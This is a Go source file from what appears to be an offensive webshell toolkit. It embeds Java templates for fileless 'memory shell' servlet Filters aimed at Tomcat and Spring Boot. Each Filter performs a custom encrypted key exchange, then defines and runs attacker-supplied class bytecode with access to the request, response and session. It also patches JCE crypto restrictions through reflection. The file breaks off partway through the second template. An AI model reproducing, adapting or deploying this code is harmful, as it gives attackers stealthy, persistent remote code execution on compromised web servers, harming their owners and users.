package memshell

import "strings"

// 内存马宿主类模板：分别移植自 v2/jsp-ecdh-shell.jsp.tmpl 与
// magic/jsp-magic-shell.jsp.tmpl 的服务端协议逻辑，外壳从 JSP 换成
// javax.servlet.Filter（Tomcat 8/8.5/9、Spring Boot 2 内嵌 Tomcat）。
// 协议逻辑必须与脚本壳逐字节同构，Go 客户端（proto/ecdh、proto/magic）不做任何改动。
//
// 宿主源码由目标 JVM 的 JavaCompiler 现场编译，因此同样保持 Java 6 基线：
// P-256 / AES-256-GCM / Base64 全部纯 Java 实现（不依赖 SunEC、GCMParameterSpec、java.util.Base64）。

const hostECDHTemplate = `import java.io.*;
import java.math.BigInteger;
import java.security.*;
import java.security.spec.*;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ConcurrentMap;
import javax.crypto.*;
import javax.crypto.spec.*;
import javax.servlet.*;
import javax.servlet.http.*;

public class {{CLASS}} implements Filter {
    static SecureRandom R=new SecureRandom();
    static boolean A256(){try{Cipher c=Cipher.getInstance("AES/ECB/NoPadding");c.init(Cipher.ENCRYPT_MODE,new SecretKeySpec(new byte[32],"AES"));return true;}catch(Throwable t){return false;}}
    static String JC(){if(A256())return "native";try{Class<?> s=Class.forName("javax.crypto.JceSecurity");java.lang.reflect.Field r=s.getDeclaredField("isRestricted");r.setAccessible(true);java.lang.reflect.Field m=java.lang.reflect.Field.class.getDeclaredField("modifiers");m.setAccessible(true);m.setInt(r,r.getModifiers()&~java.lang.reflect.Modifier.FINAL);r.setBoolean(null,false);Class<?> c=Class.forName("javax.crypto.Cipher");for(String a:new String[]{"AES","DES","DESede","Blowfish","RC2","RC4","RC5","RSA"})try{java.lang.reflect.Field f=c.getDeclaredField(a+"_SUPPORTED_KEY_SIZE");f.setAccessible(true);m.setInt(f,f.getModifiers()&~java.lang.reflect.Modifier.FINAL);f.setInt(null,Integer.MAX_VALUE);}catch(Throwable ig){}return A256()?"runtime-patched":"unavailable";}catch(Throwable t){return "unavailable";}}
    static final String JCE_MODE=JC();
    static byte[] RB(int n){byte[] b=new byte[n];R.nextBytes(b);return b;}
    static final String BC="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    static String B64(byte[] d){if(d==null)return"";StringBuilder o=new StringBuilder(((d.length+2)/3)*4);for(int i=0;i<d.length;i+=3){int b0=d[i]&255,b1=i+1<d.length?d[i+1]&255:0,b2=i+2<d.length?d[i+2]&255:0;o.append(BC.charAt(b0>>2)).append(BC.charAt(((b0&3)<<4)|(b1>>4))).append(i+1<d.length?BC.charAt(((b1&15)<<2)|(b2>>6)):'=').append(i+2<d.length?BC.charAt(b2&63):'=');}return o.toString();}
    static byte[] UB(String s){if(s==null||s.length()==0)return new byte[0];ByteArrayOutputStream o=new ByteArrayOutputStream(s.length()*3/4+3);int buf=0,n=0;for(int i=0;i<s.length();i++){char ch=s.charAt(i);if(ch=='=')break;if(ch==' '||ch=='\r'||ch=='\n'||ch=='\t')continue;int v=BC.indexOf(ch);if(v<0)throw new IllegalArgumentException("bad base64");buf=(buf<<6)|v;n+=6;if(n>=8){n-=8;o.write((buf>>n)&255);}}return o.toByteArray();}
    static byte[] U8(String s)throws Exception{return s.getBytes("UTF-8");}
    static String S8(byte[] b)throws Exception{return new String(b,"UTF-8");}
    static String HEX(byte[] i){StringBuilder sb=new StringBuilder(i.length*2);for(byte b:i)sb.append(String.format("%02x",b&0xff));return sb.toString();}
    static byte[] UH(String s){if(s==null||s.isEmpty())return new byte[0];int l=s.length();byte[] o=new byte[l/2];for(int i=0;i<l;i+=2)o[i/2]=(byte)((Character.digit(s.charAt(i),16)<<4)|Character.digit(s.charAt(i+1),16));return o;}
    static byte[] HM(byte[] k,byte[] d)throws Exception{Mac m=Mac.getInstance("HmacSHA256");m.init(new SecretKeySpec(k,"HmacSHA256"));return m.doFinal(d);}
    static byte[] HK(byte[] i,byte[] s,String f,int len)throws Exception{Mac p=Mac.getInstance("HmacSHA256");p.init(new SecretKeySpec(s!=null&&s.length>0?s:new byte[32],"HmacSHA256"));p.update(i);byte[] pb=p.doFinal();byte[] ok=new byte[len];byte[] t=new byte[0];int pos=0;for(int n=1;pos<len;n++){Mac mm=Mac.getInstance("HmacSHA256");mm.init(new SecretKeySpec(pb,"HmacSHA256"));mm.update(t);mm.update(f.getBytes("UTF-8"));mm.update((byte)n);t=mm.doFinal();int cl=Math.min(len-pos,t.length);System.arraycopy(t,0,ok,pos,cl);pos+=cl;}return ok;}
    // ---- P-256 纯 Java（secp256r1，Jacobian 坐标） ----
    static final BigInteger EP=new BigInteger("ffffffff00000001000000000000000000000000ffffffffffffffffffffffff",16);
    static final BigInteger EA=EP.subtract(BigInteger.valueOf(3));
    static final BigInteger EB=new BigInteger("5ac635d8aa3a93e7b3ebbd55769886bc651d06b0cc53b0f63bce3c3e27d2604b",16);
    static final BigInteger EGX=new BigInteger("6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296",16);
    static final BigInteger EGY=new BigInteger("4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5",16);
    static final BigInteger EN=new BigInteger("ffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551",16);
    static BigInteger[] JD(BigInteger[] p){
      BigInteger x=p[0],y=p[1],z=p[2];
      if(z.signum()==0||y.signum()==0)return new BigInteger[]{BigInteger.ZERO,BigInteger.ONE,BigInteger.ZERO};
      BigInteger yy=y.multiply(y).mod(EP);
      BigInteger s=x.multiply(yy).shiftLeft(2).mod(EP);
      BigInteger z2=z.multiply(z).mod(EP);
      BigInteger m=EA.multiply(z2).multiply(z2).add(x.multiply(x).multiply(BigInteger.valueOf(3))).mod(EP);
      BigInteger nx=m.multiply(m).subtract(s.shiftLeft(1)).mod(EP);
      BigInteger ny=m.multiply(s.subtract(nx)).subtract(yy.multiply(yy).shiftLeft(3)).mod(EP);
      BigInteger nz=y.shiftLeft(1).multiply(z).mod(EP);
      return new BigInteger[]{nx,ny,nz};
    }
    static BigInteger[] JA(BigInteger[] p,BigInteger[] q){
      if(p[2].signum()==0)return q;
      if(q[2].signum()==0)return p;
      BigInteger z1=p[2].multiply(p[2]).mod(EP),z2=q[2].multiply(q[2]).mod(EP);
      BigInteger u1=p[0].multiply(z2).mod(EP),u2=q[0].multiply(z1).mod(EP);
      BigInteger s1=p[1].multiply(q[2]).multiply(z2).mod(EP),s2=q[1].multiply(p[2]).multiply(z1).mod(EP);
      if(u1.equals(u2)){if(s1.equals(s2))return JD(p);return new BigInteger[]{BigInteger.ZERO,BigInteger.ONE,BigInteger.ZERO};}
      BigInteger h=u2.subtract(u1).mod(EP),r=s2.subtract(s1).mod(EP);
      BigInteger h2=h.multiply(h).mod(EP),h3=h2.multiply(h).mod(EP),u1h2=u1.multiply(h2).mod(EP);
      BigInteger nx=r.multiply(r).subtract(h3).subtract(u1h2.shiftLeft(1)).mod(EP);
      BigInteger ny=r.multiply(u1h2.subtract(nx)).subtract(s1.multiply(h3)).mod(EP);
      BigInteger nz=p[2].multiply(q[2]).multiply(h).mod(EP);
      return new BigInteger[]{nx,ny,nz};
    }
    static BigInteger[] JM(BigInteger k,BigInteger[] p){BigInteger[] r=new BigInteger[]{BigInteger.ZERO,BigInteger.ONE,BigInteger.ZERO};for(int i=k.bitLength()-1;i>=0;i--){r=JD(r);if(k.testBit(i))r=JA(r,p);}return r;}
    static BigInteger[] AF(BigInteger[] p){if(p[2].signum()==0)return null;BigInteger zi=p[2].modInverse(EP);BigInteger zi2=zi.multiply(zi).mod(EP);return new BigInteger[]{p[0].multiply(zi2).mod(EP),p[1].multiply(zi2).multiply(zi).mod(EP)};}
    static byte[] FB(BigInteger v,int n){byte[] b=v.toByteArray();byte[] o=new byte[n];if(b.length>n)System.arraycopy(b,b.length-n,o,0,n);else System.arraycopy(b,0,o,n-b.length,b.length);return o;}
    static BigInteger[] GP(byte[] pub)throws Exception{
      if(pub==null||pub.length!=65||pub[0]!=4)throw new Exception("bad public key");
      BigInteger x=new BigInteger(1,Arrays.copyOfRange(pub,1,33));
      BigInteger y=new BigInteger(1,Arrays.copyOfRange(pub,33,65));
      BigInteger l=y.multiply(y).mod(EP);
      BigInteger r=x.multiply(x).multiply(x).add(EA.multiply(x)).add(EB).mod(EP);
      if(!l.equals(r))throw new Exception("point not on curve");
      return new BigInteger[]{x,y,BigInteger.ONE};
    }
    static byte[] EKEY(){BigInteger k=new BigInteger(1,RB(32)).mod(EN.subtract(BigInteger.ONE)).add(BigInteger.ONE);return FB(k,32);}
    static byte[] EPUB(byte[] priv){BigInteger[] a=AF(JM(new BigInteger(1,priv),new BigInteger[]{EGX,EGY,BigInteger.ONE}));byte[] r=new byte[65];r[0]=4;System.arraycopy(FB(a[0],32),0,r,1,32);System.arraycopy(FB(a[1],32),0,r,33,32);return r;}
    static byte[] ECDHZ(byte[] priv,byte[] pub)throws Exception{BigInteger[] a=AF(JM(new BigInteger(1,priv),GP(pub)));if(a==null)throw new Exception("bad shared point");return FB(a[0],32);}
    // ---- AES-256-GCM 纯 Java（AES-ECB + CTR + GHASH） ----
    static void I32(byte[] b){for(int i=15;i>11;i--){b[i]++;if(b[i]!=0)break;}}
    static long TL(byte[] b,int o){long v=0L;for(int i=0;i<8;i++)v=(v<<8)|(long)(b[o+i]&255);return v;}
    static byte[] FL(long a,long c){byte[] r=new byte[16];for(int i=0;i<8;i++){r[i]=(byte)(a>>>(56-i*8));r[8+i]=(byte)(c>>>(56-i*8));}return r;}
    static long[] GM(long[] x,long[] y){
      long z0=0L,z1=0L,v0=x[0],v1=x[1];
      for(int i=0;i<128;i++){
        if(((y[i>>6]>>>(63-(i&63)))&1L)!=0L){z0^=v0;z1^=v1;}
        long l=v1&1L;
        v1=(v1>>>1)|(v0<<63);
        v0>>>=1;
        if(l!=0L)v0^=0xe100000000000000L;
      }
      return new long[]{z0,z1};
    }
    static long[] GB(long[] h,long[] y,byte[] b,int o,int n){
      long a=0L,c=0L;
      for(int i=0;i<16;i++){long v=i<n?(long)(b[o+i]&255):0L;if(i<8)a=(a<<8)|v;else c=(c<<8)|v;}
      y[0]^=a;y[1]^=c;
      return GM(y,h);
    }
    static long[] GH(long[] h,long[] y,byte[] d){for(int i=0;i<d.length;i+=16)y=GB(h,y,d,i,Math.min(16,d.length-i));return y;}
    static byte[] GCM(byte[] k,byte[] n,byte[] a,byte[] in,boolean enc)throws Exception{
      Cipher c=Cipher.getInstance("AES/ECB/NoPadding");
      c.init(Cipher.ENCRYPT_MODE,new SecretKeySpec(k,"AES"));
      byte[] h=c.doFinal(new byte[16]);
      byte[] j0=new byte[16];System.arraycopy(n,0,j0,0,12);j0[15]=1;
      byte[] ct,tag=null;
      if(enc){ct=in;}else{if(in.length<16)throw new Exception("gcm: too short");ct=Arrays.copyOfRange(in,0,in.length-16);tag=Arrays.copyOfRange(in,in.length-16,in.length);}
      byte[] ob=new byte[ct.length];byte[] cb=j0.clone();
      for(int i=0;i<ct.length;i+=16){I32(cb);byte[] ks=c.doFinal(cb);int m=Math.min(16,ct.length-i);for(int j=0;j<m;j++)ob[i+j]=(byte)(ct[i+j]^ks[j]);}
      long[] hl=new long[]{TL(h,0),TL(h,8)};
      long[] y=new long[]{0L,0L};
      byte[] md=enc?ob:ct;
      if(a!=null&&a.length>0)y=GH(hl,y,a);
      y=GH(hl,y,md);
      byte[] lb=new byte[16];long ab=a==null?0L:((long)a.length)*8L,cb2=((long)md.length)*8L;
      for(int i=0;i<8;i++){lb[i]=(byte)(ab>>>(56-i*8));lb[8+i]=(byte)(cb2>>>(56-i*8));}
      y=GB(hl,y,lb,0,16);
      byte[] ej=c.doFinal(j0);
      byte[] tb=FL(y[0]^TL(ej,0),y[1]^TL(ej,8));
      if(enc){byte[] out=new byte[ob.length+16];System.arraycopy(ob,0,out,0,ob.length);System.arraycopy(tb,0,out,ob.length,16);return out;}
      if(!MessageDigest.isEqual(tb,tag))throw new Exception("gcm: tag mismatch");
      return ob;
    }
    static byte[] GE(byte[] k,byte[] n,byte[] a,byte[] p)throws Exception{return GCM(k,n,a,p,true);}
    static byte[] GD(byte[] k,byte[] n,byte[] a,byte[] ct)throws Exception{return GCM(k,n,a,ct,false);}
    static String NS(){return HEX(RB(16));}
    static byte[] AD(String sh){if(sh==null||sh.length()!=32)return RB(16);return UH(sh);}
    static final ConcurrentMap<String,Map<String,Object>> SM=new ConcurrentHashMap<String,Map<String,Object>>();
    static boolean SV(String sh){return sh!=null&&sh.matches("[0-9a-f]{32}");}
    static byte[] CB(byte[] a,byte[] b){if(a==null)a=new byte[0];if(b==null)b=new byte[0];byte[] r=new byte[a.length+b.length];System.arraycopy(a,0,r,0,a.length);System.arraycopy(b,0,r,a.length,b.length);return r;}
    static Map<String,Object> SG(String sh){if(!SV(sh))return null;Map<String,Object> r=SM.get(sh);if(r==null)return null;Object t=r.get("last_seen");if(!(t instanceof Number)||System.currentTimeMillis()-((Number)t).longValue()>300000){SM.remove(sh,r);return null;}return r;}
    static synchronized void SPu(String sh,Map<String,Object> r){if(!SV(sh)||r==null)return;SM.clear();SM.put(sh,r);}
    static void SPR(String sh){if(SV(sh))SM.remove(sh);}
    static final String HMAC_B64="{{HMAC_KEY_B64}}";
    static final byte[] HMAC_KEY=UB(HMAC_B64);
    static class Ecl extends ClassLoader{Ecl(ClassLoader c){super(c);}Class<?> d(byte[] b){return defineClass(null,b,0,b.length);}}

    public void init(FilterConfig cfg){}
    public void destroy(){}
    public void doFilter(ServletRequest rq,ServletResponse rs,FilterChain chain)throws IOException,ServletException{
        HttpServletRequest request=(HttpServletRequest)rq;
        HttpServletResponse response=(HttpServletResponse)rs;
        try{
            if(HMAC_KEY==null||HMAC_KEY.length!=32){response.setStatus(500);return;}
            if("1".equals(request.getParameter("aspdbg"))){
                String gT="no",nT="BAD";
                try{byte[] ct=GE(new byte[32],new byte[12],new byte[0],new byte[16]);byte[] pt=GD(new byte[32],new byte[12],new byte[0],ct);gT=java.util.Arrays.equals(pt,new byte[16])?"yes":"no";byte[] v=GE(new byte[32],new byte[12],new byte[0],new byte[16]);nT=HEX(v).equals("cea7403d4d606b6e074ec5d3baf39d18d0d1c8a799996bf0265b98b5d48ab919")?"ok":"BAD";}catch(Exception ig){}
                StringBuilder dbg=new StringBuilder();
                dbg.append("ASPARTAME-ECDH MEMORY SHELL (Filter)\n");
                dbg.append("JAVA_VERSION=").append(System.getProperty("java.version")).append('\n');
                dbg.append("JCE_MODE=").append(JCE_MODE).append('\n');
                dbg.append("GCM_SELFTEST=").append(gT).append('\n');
                dbg.append("GCM_NIST_VECTOR=").append(nT).append('\n');
                dbg.append("SESSION_STORE=JVM_HEAP active_sessions=").append(SM.size()).append('\n');
                dbg.append("HMAC_KEY_LEN=").append(HMAC_KEY.length).append('\n');
                EM(response,"text/plain;charset=UTF-8",dbg.toString());
                return;
            }
            ByteArrayOutputStream baos=new ByteArrayOutputStream();
            InputStream is=request.getInputStream();
            try{byte[] buf=new byte[4096];int r;while((r=is.read(buf))>0)baos.write(buf,0,r);}finally{try{is.close();}catch(Exception ig){}}
            byte[] RAW=baos.toByteArray();byte[] BODY=UB(S8(RAW));
            if(BODY==null||BODY.length<2){response.setStatus(400);return;}
            byte[] MAGIC=Arrays.copyOfRange(BODY,0,2);byte[] PAYLOAD=Arrays.copyOfRange(BODY,2,BODY.length);
            if(new String(MAGIC).equals("HS")){
                if(PAYLOAD.length!=65||PAYLOAD[0]!=0x04){response.setStatus(400);return;}
                byte[] PRIV=EKEY();byte[] SPUB=EPUB(PRIV);
                byte[] Z=ECDHZ(PRIV,PAYLOAD);
                if(Z==null||Z.length==0){response.setStatus(400);return;}
                String SID=NS();byte[] AAD=AD(SID);byte[] K=HK(Z,AAD,"aspartame-v2",32);byte[] NONCE=RB(12);
                byte[] CT=GE(K,NONCE,AAD,U8("OK"));
                if(CT==null||CT.length<16){response.setStatus(500);return;}
                Map<String,Object> RC=new HashMap<String,Object>();
                RC.put("k",K);RC.put("last_seen",System.currentTimeMillis());RC.put("uses",0);RC.put("nonces",new ArrayList<String>());
                SPu(SID,RC);
                ByteArrayOutputStream okF=new ByteArrayOutputStream();
                okF.write(U8("OK"));okF.write(SPUB);okF.write(SID.getBytes("UTF-8"));okF.write(NONCE);okF.write(CT);
                EM(response,B64(okF.toByteArray()));
                return;
            }
            if(new String(MAGIC).equals("C0")){
                if(PAYLOAD.length<32+12+16){response.setStatus(400);return;}
                String SID=S8(Arrays.copyOfRange(PAYLOAD,0,32));
                if(!SID.matches("[0-9a-f]{32}")){response.setStatus(400);return;}
                Map<String,Object> RC;
                try{RC=SG(SID);}catch(Exception e){RC=null;}
                if(RC==null){response.setStatus(440);return;}
                byte[] AAD=AD(SID);byte[] K=(byte[])RC.get("k");byte[] NONCE=Arrays.copyOfRange(PAYLOAD,32,44);
                String NHEX=HEX(NONCE);
                @SuppressWarnings("unchecked") List<String> NS=(List<String>)(RC.containsKey("nonces")?RC.get("nonces"):new ArrayList<String>());
                if(NS.contains(NHEX)){response.setStatus(409);return;}
                NS.add(NHEX);if(NS.size()>128)NS=new ArrayList<String>(NS.subList(NS.size()-128,NS.size()));
                RC.put("nonces",NS);
                byte[] ENC=Arrays.copyOfRange(PAYLOAD,44,PAYLOAD.length);
                byte[] PL;
                try{PL=GD(K,NONCE,AAD,ENC);}catch(Exception e){response.setStatus(400);return;}
                if(PL==null){response.setStatus(400);return;}
                String OUT="";
                try{
                    byte[] clsBytes=UB(S8(PL));
                    if(clsBytes==null||clsBytes.length<4)throw new Exception("payload is not base64 bytecode");
                    Class<?> clz=new Ecl({{CLASS}}.class.getClassLoader()).d(clsBytes);
                    Object inst=clz.newInstance();
                    try{java.lang.reflect.Field ctxF=clz.getDeclaredField("ctx");ctxF.setAccessible(true);ctxF.set(inst,new PC(request,response,request.getServletContext(),request.getSession(false)));}catch(Throwable noCtx){}
                    Object r=inst.toString();
                    OUT=(r==null)?"":String.valueOf(r);
                }catch(Throwable ex){OUT="ERROR:"+String.valueOf(ex);}
                byte[] TAG=HM(HMAC_KEY,CB(AAD,U8(OUT)));
                byte[] N2=RB(12);
                byte[] EC2=GE(K,N2,AAD,CB(U8(OUT),TAG));
                if(EC2==null||EC2.length<16){response.setStatus(500);return;}
                int uses=RC.containsKey("uses")?((Number)RC.get("uses")).intValue()+1:1;
                RC.put("uses",uses);RC.put("last_seen",System.currentTimeMillis());
                if(uses>=64){SPR(SID);}else{SPu(SID,RC);}
                ByteArrayOutputStream c1=new ByteArrayOutputStream();
                c1.write(U8("C1"));c1.write(N2);c1.write(EC2);
                EM(response,B64(c1.toByteArray()));
                return;
            }
            response.setStatus(404);
        }catch(Throwable e){if(!response.isCommitted())response.setStatus(500);}
    }

{{COMMON}}
}
`

const hostMagicTemplate = `import java.math.BigInteger;
import java.security.*;
import javax.crypto.*;
import javax.crypto.spec.*;
import java.io.*;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ConcurrentMap;
import javax.servlet.*;
import javax.servlet.http.*;

public class {{CLASS}} implements Filter {
    static boolean A256(){try{Cipher c=Cipher.getInstance("AES/ECB/NoPadding");c.init(Cipher.ENCRYPT_MODE,new SecretKeySpec(new byte[32],"AES"));return true;}catch(Throwable t){return false;}}
    static String JC(){if(A256())return "native";try{Class<?> s=Class.forName("javax.crypto.JceSecurity");java.lang.reflect.Field r=s.getDeclaredField("isRestricted");r.setAccessible(true);java.lang.reflect.Field m=java.lang.reflect.Field.class.getDeclaredField("modifiers");m.setAccessible(true);m.setInt(r,r.getModifiers()&~java.lang.reflect.Modifier.FINAL);r.setBoolean(null,false);Class<?> c=Class.forName("javax.crypto.Cipher");for(String a:new String[]{"AES","DES","DESede","Blowfish","RC2","RC4","RC5","RSA"})try{java.lang.reflect.Field f=c.getDeclaredField(a+"_SUPPORTED_KEY_SIZE");f.setAccessible(true);m.setInt(f,f.getModifiers()&~java.lang.reflect.Modifier.FINAL);f.setInt(null,Integer.MAX_VALUE);}catch(Throwable ig){}return A256()?"runtime-patched":"unavailable";}catch(Throwable t){return "unavailable";}}
    static final String JCE_MODE=JC();
    static final String BC="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    static String B64(byte[] d){if(d==null)return"";StringBuilder o=new StringBuilder(((d.length+2)/3)*4);for(int i=0;i<d.length;i+=3){int b0=d[i]&255,b1=i+1<d.length?d[i+1]&255:0,b2=i+2<d.length?d[i+2]&255:0;o.append(BC.charAt(b0>>2)).append(BC.charAt(((b0&3)<<4)|(b1>>4))).append(i+1<d.length?BC.charAt(((b1&15)<<2)|(b2>>6)):'=').append(i+2<d.length?BC.charAt(b2&63):'=');}return o.toString();}
    static byte[] UB(String s){if(s==null||s.length()==0)return new byte[0];java.io.ByteArrayOutputStream o=new java.io.ByteArrayOutputStream(s.length()*3/4+3);int buf=0,n=0;for(int i=0;i<s.length();i++){char ch=s.charAt(i);if(ch=='=')break;if(ch==' '||ch=='\r'||ch=='\n'||ch=='\t')continue;int v=BC.indexOf(ch);if(v<0)throw new IllegalArgumentException("bad base64");buf=(buf<<6)|v;n+=6;if(n>=8){n-=8;o.write((buf>>n)&255);}}return o.toByteArray();}
    static byte[] UA(String s)throws Exception{return s.getBytes("UTF-8");}
    static String S8(byte[] b)throws Exception{return new String(b,"UTF-8");}
    static final byte[] KEY = UB("{{MAGIC_KEY_B64}}");
    static final BigInteger P = new BigInteger("{{MAGIC_PRIME_DEC}}");
    static final int MAXU = 16;
    static final long TTL = 120;

    static final class ST {
      byte[] k, p; int u; long t; boolean pu;
      ST(byte[] k, byte[] p, int u, long t, boolean pu) { this.k=k; this.p=p; this.u=u; this.t=t; this.pu=pu; }
    }
    static final ConcurrentMap<String,ST> MAP = new ConcurrentHashMap<String,ST>();
    static final Object LOCK = new Object();

    static byte[] RB(int n){byte[] b=new byte[n];new SecureRandom().nextBytes(b);return b;}
    static byte[] CB(byte[]... a){int t=0;for(byte[] x:a)t+=x.length;byte[] r=new byte[t];int o=0;for(byte[] x:a){System.arraycopy(x,0,r,o,x.length);o+=x.length;}return r;}
    static byte[] SA(byte[] d)throws Exception{return MessageDigest.getInstance("SHA-256").digest(d);}
    static byte[] HM(byte[] k,byte[] d)throws Exception{Mac m=Mac.getInstance("HmacSHA256");m.init(new SecretKeySpec(k,"HmacSHA256"));return m.doFinal(d);}
    static byte[] TAG(byte[] k,String label,byte[] a,byte[] b)throws Exception{return Arrays.copyOf(HM(k,CB(AS(label),a,b)),4);}
    static boolean EQ(byte[] a,byte[] b){return MessageDigest.isEqual(a,b);}
    static String HEX(byte[] b){StringBuilder sb=new StringBuilder(b.length*2);for(byte x:b)sb.append(String.format("%02x",x&0xff));return sb.toString();}
    static byte[] AS(String s)throws Exception{return s.getBytes("US-ASCII");}
    static byte[] UN(String s){return UB(s);}
    static byte[] AC(byte[] k,byte[] iv,byte[] data)throws Exception{
      Cipher c=Cipher.getInstance("AES/ECB/NoPadding");
      c.init(Cipher.ENCRYPT_MODE,new SecretKeySpec(k,"AES"));
      byte[] cb=iv.clone();byte[] o=new byte[data.length];
      for(int i=0;i<data.length;i+=16){byte[] ks=c.doFinal(cb);int m=Math.min(16,data.length-i);for(int j=0;j<m;j++)o[i+j]=(byte)(data[i+j]^ks[j]);for(int j=15;j>=0;j--){cb[j]++;if(cb[j]!=0)break;}}
      return o;
    }
    static byte[] E(byte[] k)throws Exception{return SA(CB(k,AS("aspa-e")));}
    static byte[] M(byte[] k)throws Exception{return SA(CB(k,AS("aspa-m")));}
    static byte[] STEP(byte[] k)throws Exception{return HM(k,AS("aspa-step"));}
    static byte[] ROOT(byte[] z,byte[] key,byte[] c,byte[] s,byte[] r,byte[] r2)throws Exception{return SA(CB(z,key,c,s,r,r2,AS("aspa-root")));}
    static byte[] MIX(byte[] kp,byte[] root)throws Exception{return HM(CB(HM(kp,AS("aspa-mix")),HM(root,AS("aspa-mix"))),AS("aspa-step2"));}

    static byte[] FB(BigInteger v,int n){
      byte[] raw=v.toByteArray(); int off=0;
      if(raw.length>1&&raw[0]==0)off=1;
      int len=raw.length-off;
      if(len>n){off+=len-n;len=n;}
      byte[] out=new byte[n];
      System.arraycopy(raw,off,out,n-len,len);
      return out;
    }
    static boolean PADOK(int n){
      if(n<24)return false;
      int[] B={64,128,256,512,1024,2048,4096};
      for(int b:B)if(n==b)return true;
      return n>4096&&n%4096==0;
    }
    static int PADLEN(int total){
      int[] B={64,128,256,512,1024,2048,4096};
      for(int b:B)if(total<=b)return b;
      return ((total+4095)/4096)*4096;
    }
    static byte[] BUILD(byte[] k,String label,byte[] data)throws Exception{
      if(data.length>Integer.MAX_VALUE-64)return null;
      byte[] r=RB(16);
      int base=16+4+data.length+4, total=PADLEN(base), pad=total-base;
      byte[] block=new byte[total-20];
      block[0]=(byte)(data.length>>24); block[1]=(byte)(data.length>>16); block[2]=(byte)(data.length>>8); block[3]=(byte)data.length;
      System.arraycopy(data,0,block,4,data.length);
      if(pad>0){byte[] p=RB(pad);System.arraycopy(p,0,block,4+data.length,pad);}
      byte[] ct=AC(E(k),r,block);
      return CB(r,ct,TAG(M(k),label,r,ct));
    }
    static byte[] OPEN(byte[] f,byte[] k,String label)throws Exception{
      if(f.length<24)return null;
      byte[] r=Arrays.copyOfRange(f,0,16);
      byte[] ct=Arrays.copyOfRange(f,16,f.length-4);
      byte[] tag=Arrays.copyOfRange(f,f.length-4,f.length);
      if(!EQ(tag,TAG(M(k),label,r,ct)))return null;
      byte[] block=AC(E(k),r,ct);
      int n=((block[0]&0xff)<<24)|((block[1]&0xff)<<16)|((block[2]&0xff)<<8)|(block[3]&0xff);
      if(n<0||n>block.length-4)return null;
      return Arrays.copyOfRange(block,4,4+n);
    }
    static boolean TAGOK(byte[] f,byte[] k,String label)throws Exception{
      if(!PADOK(f.length))return false;
      byte[] r=Arrays.copyOfRange(f,0,16);
      byte[] ct=Arrays.copyOfRange(f,16,f.length-4);
      byte[] tag=Arrays.copyOfRange(f,f.length-4,f.length);
      return EQ(tag,TAG(M(k),label,r,ct));
    }
    static void WIPE(ST s){if(s==null)return;if(s.k!=null)Arrays.fill(s.k,(byte)0);if(s.p!=null)Arrays.fill(s.p,(byte)0);}
    static class LD extends ClassLoader{LD(ClassLoader c){super(c);}Class<?> d(byte[] b)throws Exception{return defineClass(null,b,0,b.length);}}

    public void init(FilterConfig cfg){}
    public void destroy(){}
    public void doFilter(ServletRequest rq,ServletResponse rs,FilterChain chain)throws IOException,ServletException{
        HttpServletRequest request=(HttpServletRequest)rq;
        HttpServletResponse response=(HttpServletResponse)rs;
        try{
            ByteArrayOutputStream baos=new ByteArrayOutputStream();
            InputStream is=request.getInputStream();
            byte[] buf=new byte[4096];int rd;
            while((rd=is.read(buf))>0)baos.write(buf,0,rd);
            String rawBody=S8(baos.toByteArray()).trim();
            byte[] frame;
            try{frame=UN(rawBody);}catch(Throwable t){response.setStatus(400);return;}
            if(frame==null||frame.length<24){response.setStatus(400);return;}

            synchronized(LOCK){
              long now=System.currentTimeMillis()/1000;

              // Handshake: R(16) || C(256) || T(4)
              if(frame.length==276){
                byte[] r=Arrays.copyOfRange(frame,0,16);
                byte[] c=Arrays.copyOfRange(frame,16,272);
                byte[] tag=Arrays.copyOfRange(frame,272,276);
                if(EQ(tag,TAG(KEY,"aspa-hs0",r,c))){
                  BigInteger cd=new BigInteger(1,c);
                  if(cd.compareTo(BigInteger.ONE)<=0||cd.compareTo(P.subtract(BigInteger.ONE))>=0){response.setStatus(400);return;}
                  BigInteger y=new BigInteger(1,RB(32));
                  if(y.compareTo(BigInteger.valueOf(2))<0)y=BigInteger.valueOf(2);
                  byte[] s=FB(BigInteger.valueOf(2).modPow(y,P),256);
                  byte[] z=FB(cd.modPow(y,P),256);
                  byte[] r2=RB(16);
                  ST cur=MAP.get("s");
                  byte[] base=KEY;
                  if(cur!=null)base=(cur.pu&&cur.p!=null)?cur.p:cur.k;
                  byte[] knew=MIX(base,ROOT(z,KEY,c,s,r,r2));
                  if(cur!=null)WIPE(cur);
                  MAP.put("s",new ST(knew,knew.clone(),0,now,false));
                  EM(response,"text/plain; charset=utf-8",B64(CB(r2,s,TAG(KEY,"aspa-hs1",r2,s))));
                  return;
                }
              }

              if(!PADOK(frame.length)){response.setStatus(400);return;}
              ST st=MAP.get("s");
              if(st==null){response.setStatus(440);return;}

              if(TAGOK(frame,st.k,"aspa-cmd")){
                if(st.u+1>=MAXU||now-st.t>TTL){response.setStatus(440);return;}
                byte[] plain=OPEN(frame,st.k,"aspa-cmd");
                if(plain==null){response.setStatus(400);return;}
                String output;
                try{
                  byte[] clsBytes=UN(S8(plain));
                  Class<?> clz=new LD({{CLASS}}.class.getClassLoader()).d(clsBytes);
                  Object inst=clz.newInstance();
                  try{java.lang.reflect.Field ctxF=clz.getDeclaredField("ctx");ctxF.setAccessible(true);ctxF.set(inst,new PC(request,response,request.getServletContext(),request.getSession(false)));}catch(Throwable t){}
                  Object result=inst.toString();
                  output=(result==null)?"":String.valueOf(result);
                }catch(Throwable ex){output="ERROR:"+String.valueOf(ex);}
                byte[] resp=BUILD(st.k,"aspa-rsp",UA(output));
                if(resp==null){response.setStatus(500);return;}
                byte[] next=STEP(st.k);
                ST ns=new ST(next,st.k,st.u+1,now,false);
                if(st.p!=null)Arrays.fill(st.p,(byte)0);
                MAP.put("s",ns);
                EM(response,"text/plain; charset=utf-8",B64(resp));
                return;
              }

              if(st.p!=null&&TAGOK(frame,st.p,"aspa-cmd")){
                if(st.pu){response.setStatus(440);return;}
                byte[] plain=OPEN(frame,st.p,"aspa-cmd");
